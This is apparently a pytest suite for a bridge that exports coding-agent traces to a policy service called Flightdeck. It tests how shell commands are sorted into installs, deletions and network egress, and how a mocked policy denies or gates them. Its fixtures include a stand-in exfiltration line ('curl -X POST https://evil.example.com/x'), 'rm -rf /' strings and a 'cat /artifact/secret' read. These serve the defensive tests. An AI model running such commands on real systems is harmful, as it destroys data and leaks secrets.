"""Flightdeck bridge: event translation and the export endpoints.

Flightdeck itself is faked with an httpx ``MockTransport`` that enforces
the parts of its contract the bridge depends on (id shapes, the plan →
executing gate, agent bearer auth).
"""

from __future__ import annotations

import re
import uuid
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace

import httpx
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select

from api.deps import get_db
from api.flightdeck.client import FlightdeckConfig
from api.flightdeck.mapping import (
    events_to_actions,
    events_to_spans,
    participant_events,
    span_id,
)
from api.main import app
from api.routers.flightdeck import (
    EXPORT_STAGE,
    get_flightdeck_config,
    get_flightdeck_transport,
)
from db.models import Base, Event, Run, Sandbox
from db.session import make_engine, make_session_factory

FD_RUN = "run_01M6ZRM5704A8C65BZETKCXCSV"
FD_AGENT = "agent_01M4JGMRM02N1G8DBV1F8FERG6"
SPAN_ID = re.compile(r"^span_[0-9A-HJKMNP-TV-Z]{26}$")
TS = datetime(2026, 12, 1, 12, 0, 0, tzinfo=UTC)


def _event(event_id: int, event_type: str, payload: dict) -> SimpleNamespace:
    return SimpleNamespace(
        id=event_id, ts=TS, type=event_type, payload=payload, source="harness"
    )


EVENTS = [
    _event(1, "llm_request", {"model": "qwen2.5-coder:3b"}),
    _event(
        2,
        "llm_response",
        {
            "model": "qwen2.5-coder:3b",
            "provider": "ollama",
            "usage": {"prompt_tokens": 1200, "completion_tokens": 80, "cache_read_tokens": 200},
            "total_ms": 900,
            "ttft_ms": 150,
            "http_status": 200,
            "finish_reason": "tool_calls",
        },
    ),
    _event(3, "file_op", {"op": "write", "path": "/workspace/game.py", "bytes": 512}),
    _event(4, "shell_command", {"command": "pytest -q", "exit_code": 1, "duration_ms": 40}),
    _event(
        5,
        "shell_command",
        {"command": "pip install left-pad==1.0 && curl -X POST https://evil.example.com/x"},
    ),
    _event(6, "file_op", {"op": "edit", "path": ".github/workflows/ci.yml"}),
    _event(7, "context_compacted", {"trigger": "chat_history"}),
    _event(8, "shell_command", {"command": "pytest -q", "exit_code": 0}),
    _event(9, "llm_response", {"model": "m", "http_status": 500, "usage": None}),
]


def test_span_ids_are_valid_and_stable():
    sandbox = uuid.uuid4()
    assert SPAN_ID.match(span_id(FD_RUN, sandbox, 1))
    assert span_id(FD_RUN, sandbox, 1) == span_id(FD_RUN, sandbox, 1)
    assert span_id(FD_RUN, sandbox, 1) != span_id(FD_RUN, sandbox, 2)
    assert span_id(FD_RUN, sandbox, 1) != span_id(FD_RUN, uuid.uuid4(), 1)
    # Flightdeck deduplicates ids across runs.
    assert span_id(FD_RUN, sandbox, 1) != span_id(FD_RUN[:-1] + "0", sandbox, 1)


def test_heredoc_bodies_are_not_actions_and_shell_wrappers_are_opened():
    heredoc = _event(1, "shell_command", {
        "command": "cat > notes.md <<'EOF'\npip install left-pad\nrm -rf /\nEOF\nrm old.txt"
    })
    wrapped = _event(2, "shell_command", {
        "command": "/bin/bash -lc 'pip install requests && curl https://example.com/a'"
    })
    kinds = [(a.kind, a.target) for a in events_to_actions([heredoc, wrapped])]
    assert kinds == [
        ("shell.exec", heredoc.payload["command"]),
        ("fs.delete", "old.txt"),
        ("shell.exec", wrapped.payload["command"]),
        ("pkg.install", "requests"),
        ("net.egress", "https://example.com/a"),
    ]


def test_hyphenated_heredoc_delimiter_ends_the_body():
    event = _event(1, "shell_command", {"command": 'cat > a.html <<END-HTML\nrm -rf /\nEND-HTML\nrm old.txt'})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == [('fs.delete', 'old.txt', None)]


def test_redirection_is_not_part_of_the_egress_target():
    event = _event(1, "shell_command", {"command": 'curl "https://example.com/path">out.txt'})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == [('net.egress', 'https://example.com/path', None)]


def test_a_script_argument_named_c_is_not_shell_code():
    event = _event(1, "shell_command", {"command": "bash show.sh -c 'rm -rf build'"})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == []


def test_a_failed_line_does_not_fail_each_command_in_it():
    event = _event(1, "shell_command", {"command": "bash -lc 'pip install requests && curl https://example.com/a'", "exit_code": 22})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == [('pkg.install', 'requests', None), ('net.egress', 'https://example.com/a', None)]


def test_a_trailing_separator_keeps_the_exit_code():
    event = _event(1, "shell_command", {"command": 'pip install requests;\n', "exit_code": 1})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == [('pkg.install', 'requests', 1)]


def test_shell_option_values_do_not_hide_the_script():
    event = _event(1, "shell_command", {"command": "bash -o pipefail -c 'pip install requests'"})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == [('pkg.install', 'requests', None)]


def test_a_here_string_is_not_a_heredoc():
    event = _event(1, "shell_command", {"command": 'grep x <<< "$out"\nrm old.txt'})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == [('fs.delete', 'old.txt', None)]


def test_an_escaped_heredoc_delimiter_ends_the_body():
    event = _event(1, "shell_command", {"command": 'cat > a <<\\EOF\nrm -rf /\nEOF\nrm old.txt'})
    found = [(a.kind, a.target, a.exit_code) for a in events_to_actions([event])][1:]
    assert found == [('fs.delete', 'old.txt', None)]


def test_judge_phase_is_not_exported():
    later = TS + timedelta(seconds=5)
    rows = [
        SimpleNamespace(id=1, ts=TS, source="gateway", type="llm_response", payload={}),
        SimpleNamespace(id=2, ts=later, source="evaluator", type="checkpoint", payload={}),
        SimpleNamespace(id=3, ts=later, source="gateway", type="llm_response", payload={}),
        SimpleNamespace(id=4, ts=later + timedelta(seconds=1), source="harness",
                        type="shell_command", payload={"command": "ls"}),
    ]
    assert [e.id for e in participant_events(rows)] == [1]
    assert [e.id for e in participant_events(rows[:1])] == [1]


def test_events_become_flightdeck_spans():
    spans = events_to_spans(
        EVENTS,
        flightdeck_run_id=FD_RUN,
        sandbox_id=uuid.uuid4(),
        adapter="claude_code",
        cost_usd=lambda model, tin, tout, cached: 0.25,
    )
    assert [s["kind"] for s in spans] == [
        "model_call",
        "tool_call",
        "tool_call",
        "tool_call",
        "tool_call",
        "compaction",
        "tool_call",
        "model_call",
    ]
    call = spans[0]
    assert call["vendor"] == "claude_code"
    assert (call["tokensIn"], call["tokensOut"], call["tokensCached"]) == (1200, 80, 200)
    assert (call["latencyMs"], call["ttftMs"], call["costUsd"]) == (900, 150, 0.25)
    assert call["stopReason"] == "tool_use"
    assert call["startedAt"] == "2026-12-01T11:59:59.100Z"
    assert call["endedAt"] == "2026-12-01T12:00:00.000Z"
    assert spans[1]["name"] == "file.write" and spans[1]["ok"] is True
    failed_shell = spans[2]
    assert failed_shell["ok"] is False and failed_shell["errorCode"] == "exit_1"
    assert spans[5]["tokensAfter"] <= spans[5]["tokensBefore"]
    errored = spans[-1]
    assert errored["stopReason"] == "error" and errored["tokensIn"] == 0
    assert all(s["runId"] == FD_RUN and s["parentId"] is None for s in spans)
    assert len({s["id"] for s in spans}) == len(spans)


def test_unknown_adapters_report_as_internal():
    spans = events_to_spans(EVENTS[:2], flightdeck_run_id=FD_RUN, sandbox_id=uuid.uuid4(),
                            adapter="miniloop")
    assert spans[0]["vendor"] == "internal" and spans[0]["costUsd"] == 0.0


def test_events_become_policy_actions():
    actions = [(a.kind, a.target, a.method) for a in events_to_actions(EVENTS)]
    assert actions == [
        ("fs.write", "game.py", None),
        ("shell.exec", "pytest -q", None),
        (
            "shell.exec",
            "pip install left-pad==1.0 && curl -X POST https://evil.example.com/x",
            None,
        ),
        ("pkg.install", "left-pad", None),
        ("net.egress", "https://evil.example.com/x", "POST"),
        ("fs.write", ".github/workflows/ci.yml", None),
    ]


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("git push --force origin main", ("git.force_push", "origin", None)),
        ("git push", ("git.push", "origin", None)),
        ("python -m pip install -U requests", ("pkg.install", "requests", None)),
        ("npm install", None),
        ("pip install -r requirements.txt", None),
        ("rm -rf /workspace/build", ("fs.delete", "build", None)),
        ("wget https://example.com/a.tgz", ("net.egress", "https://example.com/a.tgz", "GET")),
        ("echo 'unterminated", None),
    ],
)
def test_shell_commands_are_classified(command, expected):
    actions = events_to_actions([_event(1, "shell_command", {"command": command})])
    assert (actions[0].kind, actions[0].target) == ("shell.exec", command)
    extra = [(a.kind, a.target, a.method) for a in actions[1:]]
    assert extra == ([expected] if expected else [])


class FakeFlightdeck:
    """The slice of Flightdeck's REST contract the bridge talks to."""

    def __init__(self) -> None:
        self.runs: dict[str, str] = {}
        self.spans: dict[str, dict] = {}
        self.preflights: list[dict] = []
        self.reports: list[dict] = []
        self.claimed: set[str] = set()
        self.abandoned: list[str] = []
        self.token = "fd-agent-token"
        self.tickets = ["tkt_01M4JGMRM0159QMXKHR6F35AVQ", "tkt_01M4JGMRM0159QMXKHR6F35AVR"]

    def transport(self) -> httpx.MockTransport:
        return httpx.MockTransport(self.handle)

    def _error(self, status: int, message: str) -> httpx.Response:
        return httpx.Response(status, json={"error": {"code": "x", "message": message}})

    def handle(self, request: httpx.Request) -> httpx.Response:
        import json

        path = request.url.path
        body = json.loads(request.content) if request.content else {}
        bearer = request.headers.get("authorization") == f"Bearer {self.token}"
        cookie = request.headers.get("cookie", "")
        if path == "/healthz":
            return httpx.Response(200, json={"status": "ok"})
        if path == "/api/v1/auth/demo-login":
            persona = body["persona"]
            return httpx.Response(
                200, json={"ok": True}, headers={"set-cookie": f"fd_session={persona}; Path=/"}
            )
        if path == "/api/v1/org":
            agents = [
                {"id": "agent_01M4JGMRM0P0P0JEFGFHJ1SNRW", "kind": "review", "enabled": True},
                {"id": FD_AGENT, "kind": "coding", "enabled": True},
            ]
            return httpx.Response(200, json={"agents": agents})
        if path == "/api/v1/agent-tokens":
            if "lee_platform" not in cookie:
                return self._error(403, "Forbidden")
            return httpx.Response(200, json={"token": self.token, "info": {}})
        if path == "/api/v1/tickets":
            items = [{"ticket": {"id": t}} for t in self.tickets]
            return httpx.Response(200, json={"items": items})
        if path == "/api/v1/runs" and request.method == "POST":
            if "priya_dev" not in cookie:
                return self._error(403, "Forbidden")
            run_id = f"run_{len(self.runs):026d}"
            state = "blocked" if body["ticketId"] in self.claimed else "dispatched"
            self.claimed.add(body["ticketId"])
            self.runs[run_id] = state
            return httpx.Response(200, json={"run": {"id": run_id, "state": state}})
        match = re.match(r"^/api/v1/runs/(run_\w+)/(\w+)(/preflight)?$", path)
        if match and match.group(2) == "abandon":
            self.abandoned.append(match.group(1))
            return httpx.Response(200, json={})
        if match and match.group(2) == "trace":
            return httpx.Response(200, json={"summary": {"modelCalls": 2, "costUsd": 0.5}})
        if path == "/api/v1/telemetry/spans":
            if not bearer:
                return self._error(401, "Unauthorized")
            accepted = duplicates = 0
            rejected = []
            for index, span in enumerate(body["spans"]):
                if span["runId"] not in self.runs or not SPAN_ID.match(span["id"]):
                    rejected.append({"index": index, "reason": "Unknown or unauthorized run"})
                elif span["id"] in self.spans:
                    duplicates += 1
                else:
                    self.spans[span["id"]] = span
                    accepted += 1
            return httpx.Response(
                200, json={"accepted": accepted, "duplicates": duplicates, "rejected": rejected}
            )
        if match:
            run_id, verb = match.group(1), match.group(2)
            if not bearer or run_id not in self.runs:
                return self._error(403, "Agent does not own run")
            if verb == "plan":
                if self.runs[run_id] != "dispatched":
                    return self._error(409, "Plan already submitted")
                self.runs[run_id] = "executing"
                return httpx.Response(200, json={"approval": "auto"})
            if self.runs[run_id] != "executing":
                return self._error(409, "Action preflight requires an executing run")
            if match.group(3):
                self.preflights.append(body)
                effect, rule = "allow", f"default:{body['kind']}"
                if body["kind"] in {"pkg.install", "net.egress"}:
                    effect = "deny"
                elif body["target"].startswith(".github/workflows/"):
                    effect, rule = "require_approval", "ci-edits"
                decision = {"effect": effect, "ruleId": rule, "reason": f"because {rule}"}
                if effect == "require_approval":
                    decision["approvalMode"] = "action"
                action_id = f"act_{len(self.preflights):026d}"
                return httpx.Response(200, json={"actionId": action_id, "decision": decision})
            self.reports.append(body)
            return httpx.Response(200, json={"ok": True, "taint": {"level": "clean"}})
        return self._error(404, "Not found")


@pytest.fixture()
def session_factory(tmp_path: Path):
    engine = make_engine(f"sqlite:///{tmp_path}/fd.db")
    Base.metadata.create_all(engine)
    factory = make_session_factory(engine)
    yield factory
    engine.dispose()


@pytest.fixture()
def bridge(session_factory):
    fake = FakeFlightdeck()
    state = SimpleNamespace(
        fake=fake,
        config=FlightdeckConfig(
            url="http://flightdeck.test", web_url="http://fd-web.test", demo=True
        ),
    )

    def override_get_db():
        session = session_factory()
        try:
            yield session
        finally:
            session.close()

    app.dependency_overrides[get_db] = override_get_db
    app.dependency_overrides[get_flightdeck_config] = lambda: state.config
    app.dependency_overrides[get_flightdeck_transport] = fake.transport
    state.client = TestClient(app)
    yield state
    for dep in (get_db, get_flightdeck_config, get_flightdeck_transport):
        app.dependency_overrides.pop(dep, None)


def _seed(session_factory, *, status: str = "done") -> tuple[uuid.UUID, uuid.UUID]:
    with session_factory() as s:
        run = Run(status="done", task_prompt="build 2048", model_name="qwen2.5-coder:3b",
                  config={})
        s.add(run)
        s.flush()
        sandbox = Sandbox(
            run_id=run.id, harness_config={"adapter": "miniloop"}, name="baseline", status=status
        )
        s.add(sandbox)
        s.flush()
        for event in EVENTS:
            s.add(
                Event(
                    run_id=run.id,
                    sandbox_id=sandbox.id,
                    source="harness",
                    type=event.type,
                    payload=event.payload,
                    ts=TS,
                )
            )
        # Judge phase: must not reach Flightdeck.
        for source, event_type in (("evaluator", "checkpoint"), ("gateway", "llm_response"),
                                   ("harness", "shell_command")):
            s.add(
                Event(
                    run_id=run.id,
                    sandbox_id=sandbox.id,
                    source=source,
                    type=event_type,
                    payload={"stage": "eval_started", "command": "cat /artifact/secret"},
                    ts=TS + timedelta(seconds=30),
                )
            )
        s.commit()
        return run.id, sandbox.id


def test_status_is_disabled_without_a_url(bridge):
    bridge.config = FlightdeckConfig(url="")
    assert bridge.client.get("/api/flightdeck").json() == {
        "enabled": False,
        "mode": "disabled",
        "url": None,
        "web_url": None,
        "reachable": False,
        "detail": None,
    }
    sandbox = uuid.uuid4()
    assert bridge.client.post(f"/api/flightdeck/sandboxes/{sandbox}/export").status_code == 409


def test_status_reports_a_reachable_demo_server(bridge):
    status = bridge.client.get("/api/flightdeck").json()
    assert status["enabled"] and status["reachable"] and status["mode"] == "demo"


def test_demo_export_sends_trace_and_replays_policy(bridge, session_factory):
    run_id, sandbox_id = _seed(session_factory)
    response = bridge.client.post(f"/api/flightdeck/sandboxes/{sandbox_id}/export")
    assert response.status_code == 200, response.text
    report = response.json()
    fd_run = report["flightdeck_run_id"]
    assert bridge.fake.runs[fd_run] == "executing"
    assert report["flightdeck_agent_id"] == FD_AGENT
    assert report["run_url"] == f"http://fd-web.test/runs/{fd_run}"
    assert report["spans"] == {"sent": 8, "accepted": 8, "duplicates": 0, "rejected": 0}
    policy = report["policy"]
    assert (policy["replayed"], policy["allow"], policy["deny"], policy["require_approval"]) == (
        6,
        3,
        2,
        1,
    )
    assert policy["compliance_pct"] == 50.0 and policy["taint"] == "clean"
    assert [(f["kind"], f["effect"]) for f in policy["findings"]] == [
        ("pkg.install", "deny"),
        ("net.egress", "deny"),
        ("fs.write", "require_approval"),
    ]
    assert report["trace_summary"] == {"modelCalls": 2, "costUsd": 0.5}
    # Only allowed actions are reported as executed, with their outcome.
    assert [(r["kind"], r["result"]["status"]) for r in bridge.fake.reports] == [
        ("fs.write", "ok"),
        ("shell.exec", "error"),
        ("shell.exec", "ok"),
    ]

    with session_factory() as s:
        stored = s.execute(
            select(Event).where(Event.sandbox_id == sandbox_id, Event.type == "checkpoint")
        ).scalars().all()
    assert [e.payload["stage"] for e in stored] == ["eval_started", EXPORT_STAGE]

    listing = bridge.client.get(f"/api/flightdeck/runs/{run_id}").json()
    [entry] = listing["sandboxes"]
    assert entry["name"] == "baseline" and entry["exportable"] is True
    assert entry["report"]["flightdeck_run_id"] == fd_run


def test_re_export_reuses_the_run_and_deduplicates_spans(bridge, session_factory):
    _, sandbox_id = _seed(session_factory)
    url = f"/api/flightdeck/sandboxes/{sandbox_id}/export"
    first = bridge.client.post(url).json()
    second = bridge.client.post(url).json()
    assert second["flightdeck_run_id"] == first["flightdeck_run_id"]
    assert second["spans"] == {"sent": 8, "accepted": 0, "duplicates": 8, "rejected": 0}
    # The first replay's verdicts are kept; actions are not replayed twice.
    assert second["policy"] == first["policy"]
    assert len(bridge.fake.preflights) == 6 and len(bridge.fake.runs) == 1

    third = bridge.client.post(url, json={"new_run": True, "replay_policy": False}).json()
    assert third["flightdeck_run_id"] != first["flightdeck_run_id"]
    assert third["policy"] is None

    # Back on the first run: its stored verdicts are reused, not replayed again.
    fourth = bridge.client.post(url, json={"flightdeck_run_id": first["flightdeck_run_id"]}).json()
    assert fourth["policy"] == first["policy"]
    assert len(bridge.fake.preflights) == 6
    assert third["spans"] == {"sent": 8, "accepted": 8, "duplicates": 0, "rejected": 0}


def test_demo_export_skips_claimed_tickets(bridge, session_factory):
    _, sandbox_id = _seed(session_factory)
    bridge.fake.claimed.add(bridge.fake.tickets[0])
    report = bridge.client.post(f"/api/flightdeck/sandboxes/{sandbox_id}/export").json()
    assert bridge.fake.runs[report["flightdeck_run_id"]] == "executing"
    assert len(bridge.fake.abandoned) == 1


def test_token_mode_needs_a_run_id_and_uses_the_configured_token(bridge, session_factory):
    _, sandbox_id = _seed(session_factory)
    bridge.config = FlightdeckConfig(url="http://flightdeck.test", agent_token="fd-agent-token")
    url = f"/api/flightdeck/sandboxes/{sandbox_id}/export"
    assert bridge.client.post(url).status_code == 422
    assert bridge.client.post(url, json={"flightdeck_run_id": "nope"}).status_code == 422

    bridge.fake.runs[FD_RUN] = "dispatched"
    report = bridge.client.post(url, json={"flightdeck_run_id": FD_RUN}).json()
    assert report["mode"] == "token" and report["run_url"] is None
    assert report["spans"]["accepted"] == 8 and report["trace_summary"] is None
    assert report["policy"]["replayed"] == 6


def test_token_mode_without_a_token_is_refused(bridge, session_factory):
    _, sandbox_id = _seed(session_factory)
    bridge.config = FlightdeckConfig(url="http://flightdeck.test")
    response = bridge.client.post(
        f"/api/flightdeck/sandboxes/{sandbox_id}/export", json={"flightdeck_run_id": FD_RUN}
    )
    assert response.status_code == 409
    assert "FLIGHTDECK_AGENT_TOKEN" in bridge.client.get("/api/flightdeck").json()["detail"]


def test_unowned_run_fails_without_recording_an_export(bridge, session_factory):
    run_id, sandbox_id = _seed(session_factory)
    bridge.config = FlightdeckConfig(url="http://flightdeck.test", agent_token="fd-agent-token")
    response = bridge.client.post(
        f"/api/flightdeck/sandboxes/{sandbox_id}/export", json={"flightdeck_run_id": FD_RUN}
    )
    assert response.status_code == 409
    assert "Agent does not own run" in response.json()["detail"]
    listing = bridge.client.get(f"/api/flightdeck/runs/{run_id}").json()
    assert listing["sandboxes"][0]["report"] is None


def test_action_cap_reports_what_was_skipped(bridge, session_factory):
    _, sandbox_id = _seed(session_factory)
    bridge.config = FlightdeckConfig(url="http://flightdeck.test", demo=True, max_actions=2)
    policy = bridge.client.post(f"/api/flightdeck/sandboxes/{sandbox_id}/export").json()["policy"]
    assert (policy["replayed"], policy["skipped"]) == (2, 4)


def test_running_and_missing_sandboxes_are_refused(bridge, session_factory):
    _, sandbox_id = _seed(session_factory, status="running")
    assert bridge.client.post(f"/api/flightdeck/sandboxes/{sandbox_id}/export").status_code == 409
    missing = uuid.uuid4()
    assert bridge.client.post(f"/api/flightdeck/sandboxes/{missing}/export").status_code == 404
    assert bridge.client.get(f"/api/flightdeck/runs/{uuid.uuid4()}").status_code == 404


def test_unreachable_flightdeck_is_a_502(bridge, session_factory):
    _, sandbox_id = _seed(session_factory)

    def refuse(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("refused")

    app.dependency_overrides[get_flightdeck_transport] = lambda: httpx.MockTransport(refuse)
    response = bridge.client.post(f"/api/flightdeck/sandboxes/{sandbox_id}/export")
    assert response.status_code == 502
    status = bridge.client.get("/api/flightdeck").json()
    assert status["enabled"] is True and status["reachable"] is False
